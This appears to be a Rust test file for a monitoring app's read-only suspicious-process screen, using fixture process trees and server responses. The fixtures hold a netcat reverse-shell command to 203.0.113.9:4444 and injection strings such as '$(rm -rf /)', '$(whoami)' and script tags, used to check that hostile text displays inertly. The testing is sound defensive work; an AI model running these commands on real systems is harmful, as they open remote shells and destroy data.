//! Suspicious processes on the phone (T038): a Suspicious process problem on a server opens the
//! open evidence, each piece with its reasons, where and when it ran, whether it still runs and
//! the process tree the core kept, as indented lines. Read only, and every text the server sent
//! comes through as plain text, however hostile.

mod common;

use common::{World, connected};
use runova_ffi::view::{ProcessEvidenceScreen, Section};
use serde_json::{Value, json};

const MINUTE: i64 = 60_000;

fn now_ms() -> i64 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap()
        .as_millis() as i64
}

fn node(pid: i64, parent: i64, name: &str, command: &str) -> Value {
    json!({
        "pid": pid, "parentPid": parent, "name": name, "user": "root", "cpu": 0.1,
        "commandLine": command, "cutShort": false, "reasons": [], "flagged": false,
        "main": false, "connections": [],
    })
}

fn web_shell_tree(now: i64) -> Value {
    let mut php = node(10050, 10000, "php-fpm", "'php-fpm: master process'");
    php["main"] = json!(true);
    let mut sh = node(10052, 10051, "sh", "sh -c 'nc 203.0.113.9 4444 -e /bin/sh'");
    sh["user"] = json!("www-data");
    sh["reasons"] = json!(["php-fpm started a shell"]);
    sh["flagged"] = json!(true);
    let mut nc = node(10053, 10052, "nc", "nc 203.0.113.9 4444 -e /bin/sh");
    nc["user"] = json!("www-data");
    nc["cpu"] = json!(12.345);
    nc["reasons"] = json!(["php-fpm started nc"]);
    nc["flagged"] = json!(true);
    nc["connections"] = json!(["172.18.0.3:41000 → 203.0.113.9:4444"]);
    let mut pool = node(10051, 10050, "php-fpm", "'php-fpm: pool www'");
    pool["user"] = json!("www-data");
    pool["cpu"] = Value::Null;
    json!({
        "nodes": [
            node(10000, 1, "containerd-shim", "containerd-shim -namespace moby"),
            php, pool, sh, nc,
        ],
        "truncated": false, "problem": null, "readAt": now - 5 * MINUTE,
    })
}

fn evidence(now: i64) -> Value {
    json!({
        "openCount": 2,
        "problem": null,
        "lastCheck": now - MINUTE,
        "items": [
            {"id": 7, "where": "shop-web-1", "processName": "sh", "pid": 10052,
             "reasons": ["php-fpm started a shell", "php-fpm started nc"],
             "firstSeen": now - 60 * MINUTE, "lastSeen": now - 5 * MINUTE, "occurrences": 3,
             "stillRunning": true, "tree": web_shell_tree(now)},
            {"id": 3, "where": null, "processName": "xmrig", "pid": 4242,
             "reasons": ["Named like a crypto miner"],
             "firstSeen": now - 3 * 60 * MINUTE, "lastSeen": now - 2 * 60 * MINUTE,
             "occurrences": 1, "stillRunning": false, "tree": null},
        ],
    })
}

fn overview(evidence: bool) -> Value {
    json!({
        "reachable": true, "containers": [], "stacks": [],
        "problems": [
            {"id": "alert:41", "severity": "critical",
             "title": "A suspicious process ran in shop-web-1",
             "detail": "In shop-web-1:\nphp-fpm started a shell (sh)", "evidence": evidence},
            {"id": "alert:42", "severity": "warning", "title": "/ is filling up",
             "detail": "81% full"},
        ],
    })
}

async fn on_server() -> World {
    let world = connected().await;
    world.computer.answer(
        "deploy.servers",
        json!([{"id": "srv1", "name": "Prod", "host": "10.0.0.1", "state": "online", "problem": null}]),
    );
    world.computer.answer("deploy.overview", overview(true));
    world.engine.open_section(Some(Section::Deploy));
    world
        .until(|v| !v.deploy.servers.is_empty(), "the servers")
        .await;
    world.engine.deploy_open_server("srv1".into());
    world
        .until(
            |v| {
                v.deploy
                    .server
                    .as_ref()
                    .is_some_and(|s| !s.problems.is_empty())
            },
            "the problems",
        )
        .await;
    world
}

async fn on_evidence(answer: Value) -> World {
    let world = on_server().await;
    world.computer.answer("deploy.processEvidence", answer);
    world.engine.deploy_open_process_evidence("srv1".into());
    world
        .until(
            |v| v.deploy.processes.as_ref().is_some_and(|s| !s.loading),
            "the evidence",
        )
        .await;
    world
}

fn screen(world: &World) -> ProcessEvidenceScreen {
    world.latest().unwrap().deploy.processes.unwrap()
}

#[tokio::test(flavor = "multi_thread")]
async fn a_suspicious_process_problem_names_its_server_and_others_do_not() {
    let world = on_server().await;

    let server = world.latest().unwrap().deploy.server.unwrap();
    let targets: Vec<_> = server
        .problems
        .iter()
        .map(|p| (p.id.as_str(), p.evidence.as_deref()))
        .collect();
    assert_eq!(targets, [("alert:41", Some("srv1")), ("alert:42", None)]);
}

#[tokio::test(flavor = "multi_thread")]
async fn the_screen_reads_like_the_computer() {
    let world = on_evidence(evidence(now_ms())).await;

    assert_eq!(
        world.computer.params_of("deploy.processEvidence")[0],
        Some(json!({"serverId": "srv1"}))
    );
    let s = screen(&world);
    assert_eq!(s.server_name, "Prod");
    assert!(s.problem.is_none() && s.notice.is_none() && s.empty.is_none());
    assert_eq!(s.summary.as_deref(), Some("2 open, checked 1m ago"));
    assert_eq!(
        s.read_only,
        "Kill, Stop and Mark reviewed are on the computer."
    );

    let first = &s.items[0];
    assert_eq!(first.title, "sh, PID 10052");
    assert_eq!(
        first.reasons,
        ["php-fpm started a shell", "php-fpm started nc"]
    );
    assert_eq!(first.where_when, "In shop-web-1, 5m ago, seen 3 times");
    assert_eq!(first.running.as_deref(), Some("Still running"));
    assert!(first.tree_note.is_none());
    let tree: Vec<_> = first
        .lines
        .iter()
        .map(|l| (l.depth, l.name.as_str(), l.detail.as_str()))
        .collect();
    assert_eq!(
        tree,
        [
            (0, "containerd-shim", "PID 10000, root, 0.1% CPU"),
            (1, "php-fpm", "PID 10050, root, 0.1% CPU, main process"),
            (2, "php-fpm", "PID 10051, www-data"),
            (3, "sh", "PID 10052, www-data, 0.1% CPU"),
            (4, "nc", "PID 10053, www-data, 12.3% CPU"),
        ]
    );
    let sh = &first.lines[3];
    assert!(sh.flagged);
    assert_eq!(sh.command, "sh -c 'nc 203.0.113.9 4444 -e /bin/sh'");
    assert_eq!(sh.reasons, ["php-fpm started a shell"]);
    assert_eq!(
        first.lines[4].connections,
        ["172.18.0.3:41000 → 203.0.113.9:4444"]
    );
    assert!(!first.lines[0].flagged && first.lines[0].connections.is_empty());

    let host = &s.items[1];
    assert_eq!(host.title, "xmrig, PID 4242");
    assert_eq!(host.where_when, "On the host, 2h ago");
    assert!(host.running.is_none());
    assert!(host.lines.is_empty());
    assert_eq!(
        host.tree_note.as_deref(),
        Some("Its process tree is on the computer, under Security.")
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn hostile_text_from_the_server_comes_through_as_plain_text() {
    let now = now_ms();
    let hostile = "sh -c '<img src=x onerror=alert(1)> $(rm -rf /) \"q\" '\\'' `id`'\nnext \u{202e}\u{fffd}\u{200b}\u{1f600}\0 %s {{7*7}}";
    let name = "<script>alert(1)</script>";
    let mut answer = evidence(now);
    answer["items"][0]["processName"] = json!(name);
    answer["items"][0]["where"] = json!("shop'web\"1<b>");
    answer["items"][0]["reasons"] = json!([hostile]);
    answer["items"][0]["tree"]["nodes"][3]["commandLine"] = json!(hostile);
    answer["items"][0]["tree"]["nodes"][3]["name"] = json!(name);
    answer["items"][0]["tree"]["nodes"][3]["user"] = json!("$(whoami)");
    answer["items"][0]["tree"]["nodes"][4]["connections"] = json!([hostile]);
    let world = on_evidence(answer).await;

    let item = &screen(&world).items[0];
    assert_eq!(item.title, format!("{name}, PID 10052"));
    assert_eq!(item.where_when, "In shop'web\"1<b>, 5m ago, seen 3 times");
    assert_eq!(item.reasons, [hostile]);
    let sh = &item.lines[3];
    assert_eq!(sh.command, hostile);
    assert_eq!(sh.name, name);
    assert_eq!(sh.detail, "PID 10052, $(whoami), 0.1% CPU");
    assert_eq!(item.lines[4].connections, [hostile]);
}

#[tokio::test(flavor = "multi_thread")]
async fn a_tree_with_a_loop_or_a_missing_parent_still_lists_every_process_once() {
    let now = now_ms();
    let mut answer = evidence(now);
    answer["items"][0]["tree"] = json!({
        "nodes": [
            node(20, 21, "a", "a"),
            node(21, 20, "b", "b"),
            node(30, 999, "orphan", "orphan"),
            node(31, 30, "child", "child"),
        ],
        "truncated": true, "problem": null, "readAt": now,
    });
    let world = on_evidence(answer).await;

    let item = &screen(&world).items[0];
    let mut names: Vec<_> = item
        .lines
        .iter()
        .map(|l| (l.name.as_str(), l.depth))
        .collect();
    names.sort_unstable();
    assert_eq!(names, [("a", 0), ("b", 1), ("child", 1), ("orphan", 0)]);
    assert_eq!(
        item.tree_note.as_deref(),
        Some("The core kept only part of the tree, so some processes are missing.")
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn a_deep_tree_stops_indenting_so_it_still_fits() {
    let now = now_ms();
    let mut answer = evidence(now);
    let nodes: Vec<Value> = (1..=20)
        .map(|pid| node(pid, pid - 1, "deep", "deep"))
        .collect();
    answer["items"][0]["tree"] = json!({
        "nodes": nodes, "truncated": false, "problem": null, "readAt": now,
    });
    let world = on_evidence(answer).await;

    let item = &screen(&world).items[0];
    assert_eq!(item.lines.len(), 20);
    assert_eq!(item.lines.iter().map(|l| l.depth).max(), Some(8));
}

#[tokio::test(flavor = "multi_thread")]
async fn a_cut_short_command_line_says_so() {
    let now = now_ms();
    let mut answer = evidence(now);
    answer["items"][0]["tree"]["nodes"][3]["cutShort"] = json!(true);
    let world = on_evidence(answer).await;

    let sh = &screen(&world).items[0].lines[3];
    assert_eq!(sh.note.as_deref(), Some("The command line was cut short."));
    assert!(screen(&world).items[0].lines[4].note.is_none());
}

#[tokio::test(flavor = "multi_thread")]
async fn nothing_open_says_so_and_a_core_problem_shows() {
    let world = on_evidence(json!({
        "openCount": 0,
        "problem": "The core runs in its own PID namespace, so it cannot see container processes.",
        "lastCheck": null,
        "items": [],
    }))
    .await;

    let s = screen(&world);
    assert_eq!(
        s.empty.as_deref(),
        Some("Nothing suspicious waits for a look.")
    );
    assert!(s.items.is_empty());
    assert_eq!(s.summary, None);
    assert!(s.notice.as_deref().unwrap().contains("PID namespace"));
}

#[tokio::test(flavor = "multi_thread")]
async fn a_refusal_for_a_viewer_shows_in_words() {
    let world = on_server().await;
    world.computer.refuse(
        "deploy.processEvidence",
        "forbidden",
        "Only an Admin or the Owner can see suspicious processes, since command lines can hold secrets.",
    );

    world.engine.deploy_open_process_evidence("srv1".into());
    let view = world
        .until(
            |v| {
                v.deploy
                    .processes
                    .as_ref()
                    .is_some_and(|s| s.problem.is_some())
            },
            "the problem",
        )
        .await;

    assert!(
        view.deploy
            .processes
            .unwrap()
            .problem
            .unwrap()
            .starts_with("Only an Admin or the Owner")
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn another_server_s_evidence_does_not_open_here() {
    let world = on_server().await;
    world
        .computer
        .answer("deploy.processEvidence", evidence(now_ms()));

    world.engine.deploy_open_process_evidence("srv2".into());
    tokio::time::sleep(std::time::Duration::from_millis(50)).await;

    assert!(world.latest().unwrap().deploy.processes.is_none());
    assert!(
        world
            .computer
            .params_of("deploy.processEvidence")
            .is_empty()
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn back_closes_the_screen_and_so_does_closing_the_server() {
    let world = on_evidence(evidence(now_ms())).await;

    world.engine.process_evidence_close();
    let view = world
        .until(|v| v.deploy.processes.is_none(), "closed")
        .await;
    assert!(view.deploy.server.is_some());

    world.engine.deploy_open_process_evidence("srv1".into());
    world
        .until(|v| v.deploy.processes.is_some(), "open again")
        .await;
    world.engine.deploy_close_server();
    let view = world.until(|v| v.deploy.server.is_none(), "closed").await;
    assert!(view.deploy.processes.is_none());
}

#[tokio::test(flavor = "multi_thread")]
async fn an_older_overview_without_the_flag_opens_nothing() {
    let world = connected().await;
    world.computer.answer(
        "deploy.servers",
        json!([{"id": "srv1", "name": "Prod", "host": "10.0.0.1", "state": "online", "problem": null}]),
    );
    let mut old = overview(true);
    old["problems"][0]
        .as_object_mut()
        .unwrap()
        .remove("evidence");
    world.computer.answer("deploy.overview", old);
    world.engine.open_section(Some(Section::Deploy));
    world
        .until(|v| !v.deploy.servers.is_empty(), "the servers")
        .await;
    world.engine.deploy_open_server("srv1".into());
    let view = world
        .until(
            |v| {
                v.deploy
                    .server
                    .as_ref()
                    .is_some_and(|s| !s.problems.is_empty())
            },
            "the problems",
        )
        .await;

    assert!(
        view.deploy
            .server
            .unwrap()
            .problems
            .iter()
            .all(|p| p.evidence.is_none())
    );
}
